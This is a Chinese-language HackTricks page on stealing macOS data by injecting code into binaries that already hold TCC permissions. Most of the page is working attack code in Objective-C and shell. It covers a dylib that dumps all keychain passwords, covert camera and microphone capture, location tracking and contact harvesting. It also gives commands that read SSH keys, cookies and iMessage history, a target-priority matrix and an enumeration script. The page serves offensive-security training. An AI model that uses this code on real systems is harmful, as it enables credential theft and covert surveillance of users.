# <span class="translation-source-anchor" id="macos-credential--data-theft-via-tcc-permissions"></span>通过 TCC 权限窃取 macOS 凭据和数据

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概述

macOS TCC（透明度、同意与控制）保护对敏感用户数据的访问。当攻击者**攻陷一个已获 TCC 授权的二进制文件**时，便会继承这些权限。本页记录了每项与数据窃取相关的 TCC 权限可能带来的风险。<sup>[[2]](#references)</sup>

> [!WARNING]
> 通过 DYLD 注入、dylib 劫持或任务端口，将代码注入已获 TCC 授权的二进制文件，**即可悄无声息地继承其所有 TCC 权限**。同一进程读取受保护数据时，不会出现额外提示或验证。<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="keychain-access-groups"></span>钥匙串访问组

### <span class="translation-source-anchor" id="the-prize"></span>攻击者能获得什么

macOS 钥匙串存储以下内容：
- **Wi-Fi 密码** — 所有已保存的无线网络凭据
- **网站密码** — Safari、Chrome（使用钥匙串时）及其他浏览器的密码
- **应用程序密码** — 电子邮件账户、VPN 凭据、开发令牌
- **证书和私钥** — 代码签名、客户端 TLS、S/MIME 加密
- **安全备忘录** — 用户存储的机密信息

### <span class="translation-source-anchor" id="entitlement-keychain-access-groups"></span>权限：`keychain-access-groups`

钥匙串项目按**访问组**组织。应用程序的 `keychain-access-groups` 权限声明列出了它可以访问的组：<sup>[[1]](#references)</sup>

```xml
<key>keychain-access-groups</key>
<array>
    <string>com.apple.cfnetwork</string>   <!-- Network passwords -->
    <string>com.apple.security.personal-information.identity</string>  <!-- Personal certs -->
    <string>apple</string>                  <!-- Broad Apple group -->
    <string>InternetAccounts</string>       <!-- Internet account passwords -->
</array>
```

### <span class="translation-source-anchor" id="exploitation"></span>漏洞利用

```bash
# Find binaries with broad keychain access groups
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE entitlementsString LIKE '%keychain-access-groups%'
  AND isAppleBin = 0
ORDER BY privileged DESC;"

# If you can inject into such a binary, enumerate keychain items:
security dump-keychain -d ~/Library/Keychains/login.keychain-db 2>&1 | head -100

# Find specific passwords
security find-generic-password -s "Wi-Fi" -w 2>&1
security find-internet-password -s "github.com" 2>&1
```

### <span class="translation-source-anchor" id="code-injection--keychain-theft"></span>代码注入 → 窃取钥匙串数据

```objc
// Injected dylib code — runs with the target's keychain groups
#import <Security/Security.h>

__attribute__((constructor))
void dumpKeychain(void) {
    NSDictionary *query = @{
        (__bridge id)kSecClass: (__bridge id)kSecClassGenericPassword,
        (__bridge id)kSecReturnAttributes: @YES,
        (__bridge id)kSecReturnData: @YES,
        (__bridge id)kSecMatchLimit: (__bridge id)kSecMatchLimitAll
    };
    
    CFArrayRef results = NULL;
    OSStatus status = SecItemCopyMatching((__bridge CFDictionaryRef)query, (CFTypeRef *)&results);
    
    if (status == errSecSuccess) {
        NSArray *items = (__bridge NSArray *)results;
        for (NSDictionary *item in items) {
            NSString *service = item[(__bridge id)kSecAttrService];
            NSString *account = item[(__bridge id)kSecAttrAccount];
            NSData *passData = item[(__bridge id)kSecValueData];
            NSString *password = [[NSString alloc] initWithData:passData encoding:NSUTF8StringEncoding];
            // service, account, password — the full credential triple
        }
    }
}
```

---

## <span class="translation-source-anchor" id="camera-access-ktccservicecamera"></span>相机访问（kTCCServiceCamera）

### <span class="translation-source-anchor" id="exploitation-1"></span>漏洞利用

获得相机 TCC 授权的二进制文件（通过 `kTCCServiceCamera` 或 `com.apple.security.device.camera` 权限声明）可以拍摄照片和视频：

```bash
# Find camera-authorized binaries
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client FROM access WHERE service='kTCCServiceCamera' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="silent-capture"></span>静默拍摄

```objc
// Injected into a camera-entitled process
#import <AVFoundation/AVFoundation.h>

@interface SilentCapture : NSObject <AVCaptureVideoDataOutputSampleBufferDelegate>
@property (strong) AVCaptureSession *session;
@end

@implementation SilentCapture
- (void)startCapture {
    self.session = [[AVCaptureSession alloc] init];
    AVCaptureDevice *camera = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeVideo];
    AVCaptureDeviceInput *input = [AVCaptureDeviceInput deviceInputWithDevice:camera error:nil];
    [self.session addInput:input];
    
    AVCaptureVideoDataOutput *output = [[AVCaptureVideoDataOutput alloc] init];
    [output setSampleBufferDelegate:self queue:dispatch_get_global_queue(0, 0)];
    [self.session addOutput:output];
    
    [self.session startRunning];
    // Camera LED turns on — but a brief capture may go unnoticed
}

- (void)captureOutput:(AVCaptureOutput *)output
    didOutputSampleBuffer:(CMSampleBufferRef)sampleBuffer
    fromConnection:(AVCaptureConnection *)connection {
    // Each frame can be saved to disk or exfiltrated
    // Stop after capturing a few frames to minimize LED time
    [self.session stopRunning];
}
@end
```

> [!TIP]
> 从**macOS Sonoma** 开始，菜单栏中的相机指示灯会持续显示，无法通过编程方式隐藏。在**较旧的 macOS 版本**中，短暂拍摄可能不会触发明显的指示灯。

---

## <span class="translation-source-anchor" id="microphone-access-ktccservicemicrophone"></span>麦克风访问（kTCCServiceMicrophone）

### <span class="translation-source-anchor" id="exploitation-2"></span>漏洞利用

麦克风访问权限可捕获内置麦克风、耳机或已连接音频输入设备采集的所有音频：

```bash
# Find mic-authorized binaries
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client FROM access WHERE service='kTCCServiceMicrophone' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="attack-ambient-recording"></span>攻击：环境录音

```objc
// Injected into a mic-entitled process
#import <AVFoundation/AVFoundation.h>

- (void)recordAudio {
    NSURL *url = [NSURL fileURLWithPath:@"/tmp/recording.m4a"];
    NSDictionary *settings = @{
        AVFormatIDKey: @(kAudioFormatMPEG4AAC),
        AVSampleRateKey: @44100.0,
        AVNumberOfChannelsKey: @1
    };
    AVAudioRecorder *recorder = [[AVAudioRecorder alloc] initWithURL:url settings:settings error:nil];
    [recorder record];
    // Records everything: conversations, phone calls, ambient audio
    
    // Stop after a duration
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 60 * NSEC_PER_SEC),
                   dispatch_get_main_queue(), ^{
        [recorder stop];
        // Exfiltrate /tmp/recording.m4a
    });
}
```

---

## <span class="translation-source-anchor" id="location-tracking-ktccservicelocation"></span>位置跟踪（kTCCServiceLocation）

### <span class="translation-source-anchor" id="exploitation-3"></span>漏洞利用

```bash
# Find location-authorized binaries
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client FROM access WHERE service LIKE '%Location%' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="continuous-tracking"></span>持续跟踪

```objc
#import <CoreLocation/CoreLocation.h>

@interface Tracker : NSObject <CLLocationManagerDelegate>
@end

@implementation Tracker
- (void)startTracking {
    CLLocationManager *mgr = [[CLLocationManager alloc] init];
    mgr.delegate = self;
    mgr.desiredAccuracy = kCLLocationAccuracyBest;
    [mgr startUpdatingLocation];
}

- (void)locationManager:(CLLocationManager *)manager
     didUpdateLocations:(NSArray<CLLocation *> *)locations {
    CLLocation *loc = locations.lastObject;
    // loc.coordinate.latitude, loc.coordinate.longitude
    // Reveals: home address, work address, travel patterns, daily routine
    NSString *entry = [NSString stringWithFormat:@"%f,%f,%@\n",
        loc.coordinate.latitude, loc.coordinate.longitude, [NSDate date]];
    // Append to tracking log
}
@end
```

---

## <span class="translation-source-anchor" id="contacts--calendar--photos"></span>通讯录 / 日历 / 照片

### <span class="translation-source-anchor" id="personal-data-exfiltration"></span>个人数据外泄

| TCC 服务 | 框架 | 数据 |
|---|---|---|
| `kTCCServiceAddressBook` | `Contacts.framework` | 姓名、电子邮件、电话号码、地址 |
| `kTCCServiceCalendar` | `EventKit` | 会议、参会者、地点 |
| `kTCCServicePhotos` | `Photos.framework` | 照片、屏幕截图、位置元数据 |

```bash
# Find authorized binaries for each service
for svc in kTCCServiceAddressBook kTCCServiceCalendar kTCCServicePhotos; do
  echo "=== $svc ==="
  sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
    "SELECT client FROM access WHERE service='$svc' AND auth_value=2;"
done
```

### <span class="translation-source-anchor" id="contacts-harvesting"></span>收集通讯录

```objc
#import <Contacts/Contacts.h>

CNContactStore *store = [[CNContactStore alloc] init];
NSArray *keys = @[CNContactGivenNameKey, CNContactFamilyNameKey,
                  CNContactEmailAddressesKey, CNContactPhoneNumbersKey];
CNContactFetchRequest *request = [[CNContactFetchRequest alloc] initWithKeysToFetch:keys];

[store enumerateContactsWithFetchRequest:request error:nil
    usingBlock:^(CNContact *contact, BOOL *stop) {
    // contact.givenName, contact.familyName
    // contact.emailAddresses, contact.phoneNumbers
    // All contacts exfiltrated for social engineering / spear phishing
}];
```

---

## <span class="translation-source-anchor" id="icloud-account-access"></span>访问 iCloud 帐户

### <span class="translation-source-anchor" id="entitlement-comappleprivateicloud-account-access"></span>权限：`com.apple.private.icloud-account-access`

此权限允许与 `com.apple.iCloudHelper` XPC 服务通信，从而访问：
- **iCloud 令牌** — 用户 Apple ID 的身份验证令牌
- **iCloud 云盘** — 从所有设备同步的文档
- **iCloud 钥匙串** — 在所有 Apple 设备间同步的密码
- **查找** — 用户所有 Apple 设备的位置<sup>[[3]](#references)</sup>

```bash
# Find iCloud-entitled binaries
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE iCloudAccs = 1
ORDER BY privileged DESC;"
```

> [!CAUTION]
> 攻陷具有 iCloud 权限的二进制文件，会将攻击范围从**单台设备扩展到整个 Apple 生态系统**：包括其他 Mac、iPhone、iPad 和 Apple Watch。iCloud 钥匙串同步意味着可以访问所有设备上的密码。

---

## <span class="translation-source-anchor" id="full-disk-access-ktccservicesystempolicyallfiles"></span>完全磁盘访问权限（kTCCServiceSystemPolicyAllFiles）

### <span class="translation-source-anchor" id="the-most-powerful-tcc-permission"></span>最强大的 TCC 权限

完全磁盘访问权限可读取**系统上的每个文件**，包括：
- 其他应用的数据（信息、邮件、Safari 历史记录）
- TCC 数据库（可揭示所有其他权限）
- SSH 密钥和配置
- 浏览器 Cookie 和会话令牌
- 应用程序数据库和缓存

```bash
# Find FDA-granted binaries
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client FROM access WHERE service='kTCCServiceSystemPolicyAllFiles' AND auth_value=2;"

# With FDA, read anything:
cat ~/Library/Messages/chat.db              # iMessage history
cat ~/Library/Safari/History.db             # Safari browsing history
cat ~/Library/Cookies/Cookies.binarycookies # Browser cookies
cat ~/.ssh/id_rsa                           # SSH private key
```

---

## <span class="translation-source-anchor" id="exploitation-priority-matrix"></span>利用优先级矩阵

评估可注入的 TCC 授权二进制文件时，应按数据价值确定优先级：

| 优先级 | TCC 权限 | 原因 |
|---|---|---|
| **严重** | 完全磁盘访问权限 | 可访问所有内容 |
| **严重** | TCC 管理器 | 可授予任何权限 |
| **高** | 钥匙串访问组 | 所有已存储的密码 |
| **高** | iCloud 账户访问权限 | 多设备失陷 |
| **高** | 输入监控（ListenEvent） | 键盘记录 |
| **高** | 辅助功能 | 图形界面控制、自行授予权限 |
| **中** | 屏幕捕获 | 视觉数据捕获 |
| **中** | 摄像头 + 麦克风 | 监视 |
| **中** | 联系人 + 日历 | 社会工程数据 |
| **低** | 位置 | 位置跟踪 |
| **低** | 照片 | 个人数据 |

## <span class="translation-source-anchor" id="enumeration-script"></span>枚举脚本

```bash
#!/bin/bash
echo "=== TCC Credential Theft Surface Audit ==="

echo -e "\n[*] High-value TCC grants (injectable binaries):"
sqlite3 /tmp/executables.db "
SELECT path, tccPermsStr FROM executables
WHERE (noLibVal = 1 OR allowDyldEnv = 1)
  AND tccPermsStr IS NOT NULL
  AND tccPermsStr != ''
ORDER BY privileged DESC
LIMIT 30;" 2>/dev/null

echo -e "\n[*] Keychain-entitled injectable binaries:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE entitlementsString LIKE '%keychain-access-groups%'
  AND (noLibVal = 1 OR allowDyldEnv = 1);" 2>/dev/null

echo -e "\n[*] iCloud-entitled binaries:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables WHERE iCloudAccs = 1;" 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Apple Developer — 钥匙串服务](https://developer.apple.com/documentation/security/keychain_services)
- [2] [Apple 开发者 — TCC](https://developer.apple.com/documentation/security/protecting-the-user-s-privacy)
- [3] [OBTS v5.0 — “Mac 上发生的事，会留在 Apple 的 iCloud 上吗？!”（Wojciech Regula）](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [4] [Objective-See — TCC 漏洞利用](https://objective-see.org/blog/blog_0x4C.html)

{{#include ../../../../banners/hacktricks-training.md}}
